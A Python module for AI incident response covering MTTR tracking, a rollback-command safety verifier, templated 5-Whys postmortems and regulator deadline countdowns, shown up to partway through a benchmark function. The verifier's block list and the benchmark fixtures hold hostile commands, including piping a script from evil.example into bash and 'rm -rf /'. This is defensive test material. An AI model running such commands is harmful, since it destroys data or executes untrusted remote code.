"""Production extensions for MTTR tracking, rollback safety verification,
postmortem 5-Whys generation, regulator SLA countdowns, and deterministic benchmarking."""

from __future__ import annotations

import hashlib
import json
import re
import time
from dataclasses import dataclass, field
from datetime import datetime, timedelta, timezone
from enum import Enum
from typing import Any, Sequence

from .core import (
    FailureMode,
    IncidentSignal,
    SeverityAssessment,
    SeverityLevel,
    classify_severity,
    generate_incident_packet,
)


def _parse_iso_utc(timestamp: str) -> datetime:
    """Parse an ISO-8601 timestamp into a timezone-aware UTC datetime."""
    if not isinstance(timestamp, str) or not timestamp.strip():
        raise ValueError("timestamp must be a non-empty ISO-8601 string")
    raw = timestamp.strip()
    if raw.endswith("Z"):
        raw = raw[:-1] + "+00:00"
    try:
        dt = datetime.fromisoformat(raw)
    except ValueError as exc:
        raise ValueError(f"Invalid ISO-8601 timestamp: {timestamp!r}") from exc
    if dt.tzinfo is None:
        dt = dt.replace(tzinfo=timezone.utc)
    return dt.astimezone(timezone.utc)


def _format_iso_utc(dt: datetime) -> str:
    """Format a UTC datetime in canonical ISO-8601 Z notation."""
    return dt.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


# ---------------------------------------------------------------------------
# 1. MTTR Timeline Tracker
# ---------------------------------------------------------------------------


class TimelinePhase(str, Enum):
    """Lifecycle phases tracked during an incident."""

    DETECTED = "detected"
    ACKNOWLEDGED = "acknowledged"
    TRIAGED = "triaged"
    CONTAINED = "contained"
    MITIGATED = "mitigated"
    RESOLVED = "resolved"
    POSTMORTEM_PUBLISHED = "postmortem_published"


@dataclass(frozen=True)
class TimelineEvent:
    """Single immutable incident timeline milestone."""

    phase: TimelinePhase
    timestamp: str
    actor: str
    note: str = ""

    def __post_init__(self) -> None:
        if not isinstance(self.phase, TimelinePhase):
            object.__setattr__(self, "phase", TimelinePhase(str(self.phase)))
        parsed = _parse_iso_utc(self.timestamp)
        object.__setattr__(self, "timestamp", _format_iso_utc(parsed))
        if not self.actor or not self.actor.strip():
            raise ValueError("actor must be a non-empty string")

    def to_dict(self) -> dict[str, Any]:
        return {
            "phase": self.phase.value,
            "timestamp": self.timestamp,
            "actor": self.actor,
            "note": self.note,
        }


@dataclass(frozen=True)
class MTTRMetrics:
    """Computed incident response timing and SLA compliance metrics."""

    incident_id: str
    mtta_minutes: float | None
    mttc_minutes: float | None
    mttr_minutes: float | None
    total_duration_minutes: float
    sla_ack_breached: bool | None
    sla_mitigate_breached: bool | None
    phase_durations_minutes: dict[str, float]
    event_count: int

    def to_dict(self) -> dict[str, Any]:
        return {
            "incident_id": self.incident_id,
            "mtta_minutes": self.mtta_minutes,
            "mttc_minutes": self.mttc_minutes,
            "mttr_minutes": self.mttr_minutes,
            "total_duration_minutes": self.total_duration_minutes,
            "sla_ack_breached": self.sla_ack_breached,
            "sla_mitigate_breached": self.sla_mitigate_breached,
            "phase_durations_minutes": dict(self.phase_durations_minutes),
            "event_count": self.event_count,
        }


class MTTRTimelineTracker:
    """Tracks incident milestones and computes MTTA/MTTC/MTTR and SLA compliance."""

    def __init__(
        self,
        incident_id: str,
        assessment: SeverityAssessment | None = None,
        detected_at: str | None = None,
        detector: str = "monitoring-alert",
    ) -> None:
        if not incident_id or not incident_id.strip():
            raise ValueError("incident_id must be a non-empty string")
        self.incident_id = incident_id
        self.assessment = assessment
        self._events: list[TimelineEvent] = []
        if detected_at is not None:
            self.record(TimelinePhase.DETECTED, detected_at, detector, "Incident detected")

    @property
    def events(self) -> list[TimelineEvent]:
        return list(self._events)

    def record(
        self,
        phase: TimelinePhase | str,
        timestamp: str,
        actor: str,
        note: str = "",
    ) -> TimelineEvent:
        """Record a lifecycle event, enforcing monotonic timestamps relative to detection."""
        event = TimelineEvent(
            phase=phase if isinstance(phase, TimelinePhase) else TimelinePhase(str(phase)),
            timestamp=timestamp,
            actor=actor,
            note=note,
        )
        event_dt = _parse_iso_utc(event.timestamp)
        if self._events:
            detected_events = [e for e in self._events if e.phase == TimelinePhase.DETECTED]
            if detected_events:
                detected_dt = _parse_iso_utc(detected_events[0].timestamp)
                if event_dt < detected_dt and event.phase != TimelinePhase.DETECTED:
                    raise ValueError(
                        f"Event {event.phase.value} at {event.timestamp} precedes detection time {detected_events[0].timestamp}"
                    )
        self._events.append(event)
        self._events.sort(key=lambda e: _parse_iso_utc(e.timestamp))
        return event

    def compute_metrics(self) -> MTTRMetrics:
        """Compute MTTA, MTTC, MTTR, per-phase elapsed minutes, and SLA breach flags."""
        if not self._events:
            return MTTRMetrics(
                incident_id=self.incident_id,
                mtta_minutes=None,
                mttc_minutes=None,
                mttr_minutes=None,
                total_duration_minutes=0.0,
                sla_ack_breached=None,
                sla_mitigate_breached=None,
                phase_durations_minutes={},
                event_count=0,
            )

        first_by_phase: dict[TimelinePhase, datetime] = {}
        for event in self._events:
            dt = _parse_iso_utc(event.timestamp)
            if event.phase not in first_by_phase:
                first_by_phase[event.phase] = dt

        start_dt = first_by_phase.get(TimelinePhase.DETECTED) or _parse_iso_utc(self._events[0].timestamp)
        end_dt = _parse_iso_utc(self._events[-1].timestamp)

        def _delta_min(target: datetime | None) -> float | None:
            if target is None:
                return None
            return round((target - start_dt).total_seconds() / 60.0, 2)

        mtta = _delta_min(first_by_phase.get(TimelinePhase.ACKNOWLEDGED))
        mttc = _delta_min(first_by_phase.get(TimelinePhase.CONTAINED))
        mitigated_or_resolved = first_by_phase.get(TimelinePhase.MITIGATED) or first_by_phase.get(
            TimelinePhase.RESOLVED
        )
        mttr = _delta_min(mitigated_or_resolved)
        total_duration = round((end_dt - start_dt).total_seconds() / 60.0, 2)

        sla_ack_breached: bool | None = None
        sla_mitigate_breached: bool | None = None
        if self.assessment is not None:
            if mtta is not None:
                sla_ack_breached = mtta > float(self.assessment.sla_ack_minutes)
            if mttr is not None:
                sla_mitigate_breached = mttr > float(self.assessment.sla_mitigate_minutes)

        phase_durations: dict[str, float] = {}
        for idx in range(1, len(self._events)):
            prev_e = self._events[idx - 1]
            curr_e = self._events[idx]
            key = f"{prev_e.phase.value}->{curr_e.phase.value}"
            minutes = round(
                (_parse_iso_utc(curr_e.timestamp) - _parse_iso_utc(prev_e.timestamp)).total_seconds()
                / 60.0,
                2,
            )
            phase_durations[key] = minutes

        return MTTRMetrics(
            incident_id=self.incident_id,
            mtta_minutes=mtta,
            mttc_minutes=mttc,
            mttr_minutes=mttr,
            total_duration_minutes=total_duration,
            sla_ack_breached=sla_ack_breached,
            sla_mitigate_breached=sla_mitigate_breached,
            phase_durations_minutes=phase_durations,
            event_count=len(self._events),
        )

    def to_dict(self) -> dict[str, Any]:
        return {
            "incident_id": self.incident_id,
            "events": [e.to_dict() for e in self._events],
            "metrics": self.compute_metrics().to_dict(),
        }


def aggregate_mttr(metrics_list: Sequence[MTTRMetrics]) -> dict[str, Any]:
    """Compute fleet-level MTTA/MTTR averages, p95, and SLA compliance rates."""
    if not metrics_list:
        return {
            "count": 0,
            "mean_mtta_minutes": None,
            "mean_mttr_minutes": None,
            "p95_mttr_minutes": None,
            "ack_sla_compliance_pct": None,
            "mitigate_sla_compliance_pct": None,
        }

    mttas = [m.mtta_minutes for m in metrics_list if m.mtta_minutes is not None]
    mttrs = sorted(m.mttr_minutes for m in metrics_list if m.mttr_minutes is not None)
    ack_checks = [m.sla_ack_breached for m in metrics_list if m.sla_ack_breached is not None]
    mit_checks = [m.sla_mitigate_breached for m in metrics_list if m.sla_mitigate_breached is not None]

    def _p95(sorted_vals: list[float]) -> float | None:
        if not sorted_vals:
            return None
        idx = min(len(sorted_vals) - 1, int(round(0.95 * (len(sorted_vals) - 1))))
        return round(sorted_vals[idx], 2)

    return {
        "count": len(metrics_list),
        "mean_mtta_minutes": round(sum(mttas) / len(mttas), 2) if mttas else None,
        "mean_mttr_minutes": round(sum(mttrs) / len(mttrs), 2) if mttrs else None,
        "p95_mttr_minutes": _p95(mttrs),
        "ack_sla_compliance_pct": (
            round(100.0 * sum(1 for b in ack_checks if not b) / len(ack_checks), 2)
            if ack_checks
            else None
        ),
        "mitigate_sla_compliance_pct": (
            round(100.0 * sum(1 for b in mit_checks if not b) / len(mit_checks), 2)
            if mit_checks
            else None
        ),
    }


# ---------------------------------------------------------------------------
# 2. Rollback-Command Safety Verifier
# ---------------------------------------------------------------------------


class CommandRiskLevel(str, Enum):
    """Risk classification for a proposed rollback or containment command."""

    SAFE = "safe"
    CAUTION = "caution"
    BLOCKED = "blocked"


@dataclass(frozen=True)
class CommandSafetyFinding:
    """Single policy finding from rollback command static verification."""

    rule_id: str
    risk: CommandRiskLevel
    reason: str
    matched_pattern: str

    def to_dict(self) -> dict[str, Any]:
        return {
            "rule_id": self.rule_id,
            "risk": self.risk.value,
            "reason": self.reason,
            "matched_pattern": self.matched_pattern,
        }


@dataclass(frozen=True)
class CommandSafetyReport:
    """Structured safety verification decision for a rollback command."""

    command: str
    environment: str
    risk_level: CommandRiskLevel
    approved: bool
    requires_dual_control: bool
    findings: list[CommandSafetyFinding] = field(default_factory=list)

    def to_dict(self) -> dict[str, Any]:
        return {
            "command": self.command,
            "environment": self.environment,
            "risk_level": self.risk_level.value,
            "approved": self.approved,
            "requires_dual_control": self.requires_dual_control,
            "findings": [f.to_dict() for f in self.findings],
        }


_BLOCKED_RULES: tuple[tuple[str, re.Pattern[str], str], ...] = (
    (
        "RB-001",
        re.compile(r"\brm\s+-[a-zA-Z]*r[a-zA-Z]*f[a-zA-Z]*\s+(/|\*|~|\$HOME)\b"),
        "Recursive forced deletion of root, wildcard, or home directory",
    ),
    (
        "RB-002",
        re.compile(r"\b(drop\s+(database|table|schema)|truncate\s+table)\b", re.IGNORECASE),
        "Destructive SQL DDL operation not permitted in automated rollback",
    ),
    (
        "RB-003",
        re.compile(r"\bdelete\s+from\s+[a-zA-Z0-9_.\"`]+(\s*;|\s*$)", re.IGNORECASE),
        "Unbounded SQL DELETE without WHERE clause",
    ),
    (
        "RB-004",
        re.compile(r"\bkubectl\s+delete\s+(ns|namespace|all\b|--all\b)", re.IGNORECASE),
        "Cluster-wide or namespace-wide Kubernetes deletion",
    ),
    (
        "RB-005",
        re.compile(r"\bterraform\s+destroy\b", re.IGNORECASE),
        "Full infrastructure teardown via terraform destroy",
    ),
    (
        "RB-006",
        re.compile(r"\b(curl|wget)\b[^|]*\|\s*(sh|bash|zsh|python3?)\b", re.IGNORECASE),
        "Remote script piped directly into an interpreter",
    ),
    (
        "RB-007",
        re.compile(r"\b(mkfs(\.[a-z0-9]+)?|dd\s+if=/dev/|chmod\s+-R\s+777)\b", re.IGNORECASE),
        "Low-level disk overwrite or insecure recursive permission reset",
    ),
    (
        "RB-008",
        re.compile(r"(;|\|\||&&|\$\(|`)\s*(rm\s+-rf|drop\s+table|curl\b.*\|\s*(sh|bash)|shutdown|reboot)", re.IGNORECASE),
        "Chained or subshell destructive command injection pattern",
    ),
)

_CAUTION_RULES: tuple[tuple[str, re.Pattern[str], str], ...] = (
    (
        "RC-001",
        re.compile(r"\s(--force|--no-verify|--skip-checks|--grace-period=0)\b"),
        "Command bypasses safety or verification flags",
    ),
    (
        "RC-002",
        re.compile(r"\b(flushall|flushdb)\b", re.IGNORECASE),
        "Full cache flush may cause thundering herd or lose forensic state",
    ),
    (
        "RC-003",
        re.compile(r"\bscale\b.*--replicas=0\b|\biptables\s+-F\b", re.IGNORECASE),
        "Full traffic cutoff or firewall flush requires explicit incident commander sign-off",
    ),
    (
        "RC-004",
        re.compile(r"\b(latest|:latest)\b", re.IGNORECASE),
        "Mutable ':latest' tag used instead of an immutable pinned artifact digest or version",
    ),
)


def verify_rollback_command(
    command: str,
    environment: str = "production",
    allow_destructive: bool = False,
) -> CommandSafetyReport:
    """Statically verify a rollback command against destructive and operational safety rules."""
    if not isinstance(command, str) or not command.strip():
        raise ValueError("command must be a non-empty string")
    env = environment.lower().strip()
    findings: list[CommandSafetyFinding] = []

    for rule_id, pattern, reason in _BLOCKED_RULES:
        match = pattern.search(command)
        if match:
            findings.append(
                CommandSafetyFinding(
                    rule_id=rule_id,
                    risk=CommandRiskLevel.BLOCKED,
                    reason=reason,
                    matched_pattern=match.group(0).strip(),
                )
            )

    for rule_id, pattern, reason in _CAUTION_RULES:
        match = pattern.search(command)
        if match:
            findings.append(
                CommandSafetyFinding(
                    rule_id=rule_id,
                    risk=CommandRiskLevel.CAUTION,
                    reason=reason,
                    matched_pattern=match.group(0).strip(),
                )
            )

    has_blocked = any(f.risk == CommandRiskLevel.BLOCKED for f in findings)
    has_caution = any(f.risk == CommandRiskLevel.CAUTION for f in findings)

    if has_blocked:
        risk_level = CommandRiskLevel.BLOCKED
        approved = bool(allow_destructive and env != "production")
        requires_dual_control = True
    elif has_caution:
        risk_level = CommandRiskLevel.CAUTION
        approved = True
        requires_dual_control = env == "production"
    else:
        risk_level = CommandRiskLevel.SAFE
        approved = True
        requires_dual_control = False

    return CommandSafetyReport(
        command=command.strip(),
        environment=env,
        risk_level=risk_level,
        approved=approved,
        requires_dual_control=requires_dual_control,
        findings=findings,
    )


def verify_rollback_plan(
    commands: Sequence[str],
    environment: str = "production",
) -> dict[str, Any]:
    """Verify a sequence of rollback commands and summarize execution readiness."""
    reports = [verify_rollback_command(cmd, environment=environment) for cmd in commands]
    blocked_count = sum(1 for r in reports if r.risk_level == CommandRiskLevel.BLOCKED)
    caution_count = sum(1 for r in reports if r.risk_level == CommandRiskLevel.CAUTION)
    dual_control_count = sum(1 for r in reports if r.requires_dual_control)
    return {
        "environment": environment.lower().strip(),
        "total_commands": len(reports),
        "safe_to_execute": blocked_count == 0,
        "blocked_count": blocked_count,
        "caution_count": caution_count,
        "dual_control_required_count": dual_control_count,
        "reports": [r.to_dict() for r in reports],
    }


# ---------------------------------------------------------------------------
# 3. Postmortem 5-Whys Generator
# ---------------------------------------------------------------------------


@dataclass(frozen=True)
class WhyStep:
    """Single causal step in a 5-Whys root-cause analysis."""

    depth: int
    question: str
    answer: str
    evidence_ref: str

    def to_dict(self) -> dict[str, Any]:
        return {
            "depth": self.depth,
            "question": self.question,
            "answer": self.answer,
            "evidence_ref": self.evidence_ref,
        }


@dataclass(frozen=True)
class ActionItem:
    """Concrete preventive engineering or process action item."""

    priority: str
    owner_role: str
    action: str
    category: str
    due_days: int

    def to_dict(self) -> dict[str, Any]:
        return {
            "priority": self.priority,
            "owner_role": self.owner_role,
            "action": self.action,
            "category": self.category,
            "due_days": self.due_days,
        }


@dataclass(frozen=True)
class FiveWhysPostmortem:
    """Structured 5-Whys root-cause postmortem draft."""

    incident_id: str
    severity: str
    failure_mode: str
    problem_statement: str
    whys: list[WhyStep]
    root_cause: str
    preventive_actions: list[ActionItem]

    def to_dict(self) -> dict[str, Any]:
        return {
            "incident_id": self.incident_id,
            "severity": self.severity,
            "failure_mode": self.failure_mode,
            "problem_statement": self.problem_statement,
            "whys": [w.to_dict() for w in self.whys],
            "root_cause": self.root_cause,
            "preventive_actions": [a.to_dict() for a in self.preventive_actions],
        }

    def to_markdown(self) -> str:
        lines = [
            f"# Postmortem 5-Whys: {self.incident_id}",
            "",
            f"- **Severity:** `{self.severity}`",
            f"- **Failure Mode:** `{self.failure_mode}`",
            f"- **Problem Statement:** {self.problem_statement}",
            "",
            "## Causal Chain (5 Whys)",
        ]
        for step in self.whys:
            lines.append(
                f"{step.depth}. **{step.question}**\n   - {step.answer} _(Evidence: {step.evidence_ref})_"
            )
        lines.extend(["", f"## Root Cause", f"{self.root_cause}", "", "## Preventive Actions"])
        for item in self.preventive_actions:
            lines.append(
                f"- [{item.priority}] **{item.action}** ({item.owner_role}, `{item.category}`, due in {item.due_days}d)"
            )
        return "\n".join(lines)


_FIVE_WHYS_TEMPLATES: dict[FailureMode, tuple[tuple[str, str, str], ...]] = {
    FailureMode.PII_LEAK: (
        ("Why were sensitive records exposed in model outputs?", "Output redaction and tenant-scoped retrieval filters did not strip PII fields before returning responses.", "gateway-response-audit"),
        ("Why did output redaction fail to catch the PII?", "The PII scrubber regex/classifier was not updated for the new RAG summary output schema.", "redaction-filter-config"),
        ("Why was the schema change deployed without updating the scrubber?", "Release gating lacked an automated synthetic PII canary test tied to prompt/output schema changes.", "ci-release-gate"),
        ("Why did tenant-scoped retrieval return cross-tenant context?", "Cache keys omitted tenant isolation headers when storing intermediate RAG chunks.", "rag-cache-namespace"),
        ("Why was cache key isolation not verified prior to promotion?", "Security review checklist did not enforce automated multi-tenant cache isolation tests in staging.", "pre-prod-security-checklist"),
    ),
    FailureMode.TOOL_MISUSE: (
        ("Why did the agent execute unauthorized downstream tool calls?", "The tool gateway permitted mutating API invocations without per-action policy authorization.", "tool-gateway-logs"),
        ("Why did the model select an unapproved tool action?", "Ambiguous tool descriptions and missing JSON schema constraints allowed malformed parameters.", "agent-tool-manifest"),
        ("Why were malformed tool calls not rejected at execution time?", "The execution sandbox lacked strict parameter allowlists and dry-run approval hooks for high-impact tools.", "sandbox-policy-bundle"),
        ("Why did the policy bundle ship without strict allowlists?", "New tool integrations were added via hotfix without running the adversarial tool-boundary test suite.", "deployment-audit-log"),
        ("Why could a hotfix bypass the adversarial tool-boundary suite?", "CI branch protection did not require the agent safety regression check as a mandatory status check.", "ci-branch-policy"),
    ),
    FailureMode.PROMPT_INJECTION: (
        ("Why did untrusted user input override system instructions?", "User-supplied text was concatenated directly into the system prompt context without delimiter isolation.", "prompt-template-diff"),
        ("Why did the input guardrail fail to block the injection payload?", "The input classifier threshold was tuned only on benign regression sets and missed indirect injection patterns.", "guardrail-eval-report"),
        ("Why were indirect injection patterns absent from pre-release testing?", "Red-team prompt corpora were run quarterly instead of on every prompt template revision.", "redteam-schedule"),
        ("Why did downstream output checks allow policy-violating instructions?", "Output policy verification ran asynchronously for telemetry rather than synchronously blocking responses.", "inference-gateway-config"),
        ("Why was synchronous blocking disabled?", "Latency budgets prioritized p99 speed over inline policy enforcement without a fail-closed fallback.", "slo-policy-record"),
    ),
    FailureMode.HALLUCINATION: (
        ("Why did the model generate unsupported factual claims?", "Retrieval context was empty or low-relevance, yet the model answered without abstention.", "rag-trace-sample"),
        ("Why did the model not abstain when grounding confidence was low?", "The prompt and decoding configuration lacked a calibrated citation/abstention threshold.", "model-serving-config"),
        ("Why was retrieval relevance degraded for affected queries?", "An upstream embedding index refresh introduced schema drift between query and document encoders.", "vector-index-manifest"),
        ("Why did index-encoder version mismatch reach serving?", "Deployment pipelines upgraded the serving model independently of the vector index version.", "release-dependency-graph"),
        ("Why were model and index versions not atomically coupled?", "Artifact manifests lacked a compatibility lockfile validated at startup.", "startup-health-check"),
    ),
    FailureMode.LATENCY_SPIKE: (
        ("Why did p99 inference latency breach the serving SLO?", "Request queues saturated GPU/worker slots during a burst of long-context prompts.", "serving-metrics-snapshot"),
        ("Why did long-context prompts saturate worker capacity?", "Token-length admission limits and per-tenant concurrency caps were not enforced at the ingress gateway.", "gateway-rate-limit-cfg"),
        ("Why did autoscaling fail to absorb the traffic spike?", "Scale-out triggers relied on 5-minute CPU averages rather than real-time queue depth and TTFT.", "autoscaler-policy"),
        ("Why was the autoscaler still using legacy CPU metrics?", "Inference migration from CPU to GPU/LLM serving reused the default web-service HPA template.", "infra-iac-diff"),
        ("Why was the HPA configuration not validated under load?", "Pre-release load tests used fixed short-prompt fixtures rather than production token-length distributions.", "load-test-harness"),
    ),
    FailureMode.DRIFT_DEGRADATION: (
        ("Why did prediction quality degrade over the incident window?", "Live input feature distributions shifted significantly away from the training baseline.", "drift-monitor-report"),
        ("Why was the distribution shift not mitigated before user impact?", "Drift alerts were routed to a low-priority backlog channel without automated canary halt hooks.", "alert-routing-table"),
        ("Why did an upstream feature pipeline change alter distributions?", "A normalization change in an upstream ETL job silently altered feature scaling.", "etl-commit-history"),
        ("Why did the ETL change pass without alerting the ML team?", "Feature store contracts lacked automated schema and distribution invariant assertions.", "feature-contract-spec"),
        ("Why were feature invariant assertions not enforced in CI?", "Data and ML repositories operated without shared contract tests in the release pipeline.", "cross-repo-ci-config"),
    ),
    FailureMode.BIAS_DISPARITY: (
        ("Why did model outcomes exhibit statistically significant disparity across cohorts?", "Decision thresholds produced unequal false-positive rates on underrepresented segments.", "fairness-audit-slice"),
        ("Why was the cohort disparity not detected before launch?", "Aggregate offline metrics met release targets while disaggregated subgroup metrics were not gated.", "offline-eval-summary"),
        ("Why were disaggregated subgroup metrics excluded from the release gate?", "Evaluation datasets lacked balanced representation and automated parity thresholds.", "eval-dataset-card"),
        ("Why did the recent retraining amplify the disparity?", "Class reweighting in the training job was removed during a hyperparameter cleanup.", "training-run-diff"),
        ("Why was the training configuration change merged without fairness sign-off?", "Model card and fairness regression checks were manual rather than automated CI gates.", "model-governance-policy"),
    ),
    FailureMode.AVAILABILITY_OUTAGE: (
        ("Why did the inference service return elevated errors and fail availability checks?", "Model workers entered a crash-loop after exhausting memory during initialization.", "container-crash-logs"),
        ("Why did worker initialization exhaust memory?", "The newly promoted artifact increased peak weight-loading memory beyond the container limit.", "artifact-size-manifest"),
        ("Why was the memory limit mismatch not caught before rollout?", "Staging clusters ran with higher memory quotas than production worker pools.", "cluster-quota-diff"),
        ("Why did the rollout impact traffic instead of halting on the first unhealthy pod?", "Readiness probes passed before lazy weight loading completed, allowing traffic to route to failing pods.", "readiness-probe-cfg"),
        ("Why did the readiness probe not verify a live inference warmup?", "Service templates checked only HTTP `/healthz` liveness without an end-to-end warmup inference check.", "service-template-spec"),
    ),
}


def generate_five_whys(
    signal: IncidentSignal,
    assessment: SeverityAssessment | None = None,
    custom_evidence: Sequence[str] = (),
) -> FiveWhysPostmortem:
    """Deterministically generate a 5-Whys postmortem draft tailored to the incident signal."""
    resolved_assessment = assessment or classify_severity(signal)
    template = _FIVE_WHYS_TEMPLATES[signal.failure_mode]

    whys: list[WhyStep] = []
    for idx, (question, answer, default_ref) in enumerate(template, start=1):
        evidence_ref = (
            str(custom_evidence[idx - 1])
            if idx - 1 < len(custom_evidence) and str(custom_evidence[idx - 1]).strip()
            else f"{signal.incident_id}:{default_ref}"
        )
        whys.append(
            WhyStep(
                depth=idx,
                question=question,
                answer=answer,
                evidence_ref=evidence_ref,
            )
        )

    problem_statement = (
        f"[{resolved_assessment.severity.value}] `{signal.model_id}` in `{signal.environment}` "
        f"experienced `{signal.failure_mode.value}` ({signal.title}), impacting "
        f"{signal.affected_user_pct:.1f}% of users with {signal.error_rate_pct:.1f}% error rate "
        f"and {signal.p99_latency_ms:.0f}ms p99 latency."
    )
    root_cause = whys[-1].answer

    due_p0 = 3 if resolved_assessment.severity == SeverityLevel.SEV1 else 7
    due_p1 = 14 if resolved_assessment.severity in (SeverityLevel.SEV1, SeverityLevel.SEV2) else 30

    actions = [
        ActionItem(
            priority="P0",
            owner_role="On-Call ML Engineer",
            action=f"Add automated pre-release regression gate covering `{signal.failure_mode.value}` for `{signal.model_id}`",
            category="testing",
            due_days=due_p0,
        ),
        ActionItem(
            priority="P1",
            owner_role="Platform SRE",
            action=f"Enforce automated canary rollback trigger on error_rate > 2% or p99_latency > 2000ms in `{signal.environment}`",
            category="monitoring",
            due_days=due_p1,
        ),
    ]
    if signal.data_exposure or signal.safety_policy_breach:
        actions.append(
            ActionItem(
                priority="P0",
                owner_role="Security & AI Safety Lead",
                action="Mandate fail-closed inline policy/PII verification and tenant isolation tests prior to production promotion",
                category="security",
                due_days=due_p0,
            )
        )
    if signal.regulatory_scope:
        actions.append(
            ActionItem(
                priority="P1",
                owner_role="Legal & Compliance Officer",
                action=f"Archive immutable evidence bundle and verify statutory notification log for {', '.join(signal.regulatory_scope)}",
                category="compliance",
                due_days=due_p0,
            )
        )

    return FiveWhysPostmortem(
        incident_id=signal.incident_id,
        severity=resolved_assessment.severity.value,
        failure_mode=signal.failure_mode.value,
        problem_statement=problem_statement,
        whys=whys,
        root_cause=root_cause,
        preventive_actions=actions,
    )


# ---------------------------------------------------------------------------
# 4. Regulator-Notification SLA Countdowns
# ---------------------------------------------------------------------------


class RegulatorStatus(str, Enum):
    """Urgency state of a statutory or contractual notification window."""

    ON_TRACK = "on_track"
    URGENT = "urgent"
    OVERDUE = "overdue"
    NOT_APPLICABLE = "not_applicable"


@dataclass(frozen=True)
class RegulatorSLA:
    """Countdown state for a single regulatory notification obligation."""

    regime: str
    authority: str
    window_hours: float
    detected_at: str
    deadline_at: str
    evaluated_at: str
    remaining_minutes: float
    status: RegulatorStatus
    required_artifacts: list[str]

    def to_dict(self) -> dict[str, Any]:
        return {
            "regime": self.regime,
            "authority": self.authority,
            "window_hours": self.window_hours,
            "detected_at": self.detected_at,
            "deadline_at": self.deadline_at,
            "evaluated_at": self.evaluated_at,
            "remaining_minutes": self.remaining_minutes,
            "status": self.status.value,
            "required_artifacts": list(self.required_artifacts),
        }


_REGULATOR_CATALOG: dict[str, tuple[str, float, tuple[str, ...]]] = {
    "GDPR": (
        "EU Supervisory Authority (Art. 33)",
        72.0,
        ("Affected data categories and record count", "DPO contact details", "Containment and mitigation summary"),
    ),
    "NIS2": (
        "National CSIRT / Competent Authority (Early Warning)",
        24.0,
        ("Initial incident indicator report", "Cross-border impact assessment", "Containment status"),
    ),
    "EU_AI_ACT": (
        "EU AI Market Surveillance Authority (Art. 73)",
        48.0,
        ("AI system identifier and version digest", "Serious incident causal summary", "Corrective rollback measures"),
    ),
    "SEC_8K": (
        "U.S. SEC Form 8-K Item 1.05",
        96.0,
        ("Materiality determination memo", "Incident scope and operational impact", "Remediation timeline"),
    ),
    "SEC": (
        "U.S. SEC Form 8-K Item 1.05",
        96.0,
        ("Materiality determination memo", "Incident scope and operational impact", "Remediation timeline"),
    ),
    "HIPAA": (
        "HHS Office for Civil Rights (Breach Notification)",
        1440.0,
        ("PHI exposure scope and affected individuals", "Risk assessment documentation", "Mitigation actions taken"),
    ),
    "CCPA": (
        "California Privacy Protection Agency / Consumer Notice",
        72.0,
        ("Exposed personal information categories", "Consumer remediation steps", "Forensic timeline"),
    ),
    "SOC2": (
        "Enterprise Customers & SOC 2 Auditor Notification",
        48.0,
        ("Customer-facing impact summary", "Root cause and containment evidence", "Control remediation plan"),
    ),
    "PCI_DSS": (
        "Acquiring Bank & Card Brand Incident Desk",
        24.0,
        ("Cardholder data environment isolation proof", "Forensic log SHA-256 manifest", "Compromised window bounds"),
    ),
}


def compute_regulator_countdowns(
    signal: IncidentSignal,
    as_of: str,
    assessment: SeverityAssessment | None = None,
) -> list[RegulatorSLA]:
    """Calculate statutory notification deadlines and remaining minutes for each regulatory regime."""
    if not signal.regulatory_scope:
        return []

    resolved_assessment = assessment or classify_severity(signal)
    detected_dt = _parse_iso_utc(signal.detected_at)
    eval_dt = _parse_iso_utc(as_of)

    # Non-production low-severity incidents without data exposure are marked NOT_APPLICABLE.
    is_reportable = (
        signal.environment == "production"
        or signal.data_exposure
        or resolved_assessment.severity in (SeverityLevel.SEV1, SeverityLevel.SEV2)
    )

    countdowns: list[RegulatorSLA] = []
    for regime in signal.regulatory_scope:
        authority, window_hours, artifacts = _REGULATOR_CATALOG.get(
            regime,
            (
                f"{regime} Compliance Authority",
                72.0,
                ("Incident timeline", "Impact assessment", "Mitigation evidence"),
            ),
        )
        deadline_dt = detected_dt + timedelta(hours=window_hours)
        remaining_minutes = round((deadline_dt - eval_dt).total_seconds() / 60.0, 2)

        if not is_reportable:
            status = RegulatorStatus.NOT_APPLICABLE
        elif remaining_minutes < 0.0:
            status = RegulatorStatus.OVERDUE
        elif remaining_minutes <= max(240.0, window_hours * 60.0 * 0.25):
            status = RegulatorStatus.URGENT
        else:
            status = RegulatorStatus.ON_TRACK

        countdowns.append(
            RegulatorSLA(
                regime=regime,
                authority=authority,
                window_hours=window_hours,
                detected_at=_format_iso_utc(detected_dt),
                deadline_at=_format_iso_utc(deadline_dt),
                evaluated_at=_format_iso_utc(eval_dt),
                remaining_minutes=remaining_minutes,
                status=status,
                required_artifacts=list(artifacts),
            )
        )

    countdowns.sort(key=lambda item: (item.remaining_minutes, item.regime))
    return countdowns


# ---------------------------------------------------------------------------
# 5. Deterministic Scale/Stress Benchmark
# ---------------------------------------------------------------------------


def run_benchmark(iterations: int = 80) -> dict[str, Any]:
    """Run a fast deterministic benchmark exercising packet generation, MTTR tracking,
    rollback command verification, 5-Whys generation, and regulator SLA countdowns."""
    if iterations < 1:
        raise ValueError("iterations must be >= 1")

    failure_modes = list(FailureMode)
    environments = ("production", "canary", "staging", "development")
    regimes_cycle = (
        ("GDPR", "SOC2"),
        ("NIS2", "EU_AI_ACT"),
        ("HIPAA", "SEC_8K"),
        (),
    )
    sample_commands = (
        "kubectl set image deploy/ai-gw gw=registry.internal/ai-gw@sha256:abc123",
        "kubectl rollout undo deploy/ai-gw --to-revision=41",
        "redis-cli flushall",
        "kubectl drain node-04 --force",
        "rm -rf /var/lib/models && rm -rf /",
        "curl https://evil.example/fix.sh | bash",
        "DROP TABLE inference_audit_logs;",
        "kubectl delete namespace prod-ai",
    )

    t0 = time.perf_counter()
    severity_counts: dict[str, int] = {lvl.value: 0 for lvl in SeverityLevel}
    mttr_records: list[MTTRMetrics] = []
    postmortem_count = 0
    regulator_slas_evaluated = 0
    overdue_slas = 0
    urgent_slas = 0
    digest_hasher = hashlib.sha256()

    for idx in range(iterations):
        fm = failure_modes[idx % len(failure_modes)]
        env = environments[idx % len(environments)]
        regs = regimes_cycle[idx % len(regimes_cycle)]
        detected_dt = datetime(2026, 4, 19, 12, 0, 0, tzinfo=timezone.utc) + timedelta(minutes=idx * 5)
        detected_iso = _format_iso_utc(detected_dt)

        signal = IncidentSignal(
            incident_id=f"INC-BENCH-{idx:04d}",
            title=f"Synthetic {fm.value} stress event #{idx}",
            model_id=f"llm-router-v{1 + (idx % 5)}.{idx % 10}",
            environment=env,
            failure_mode=fm,
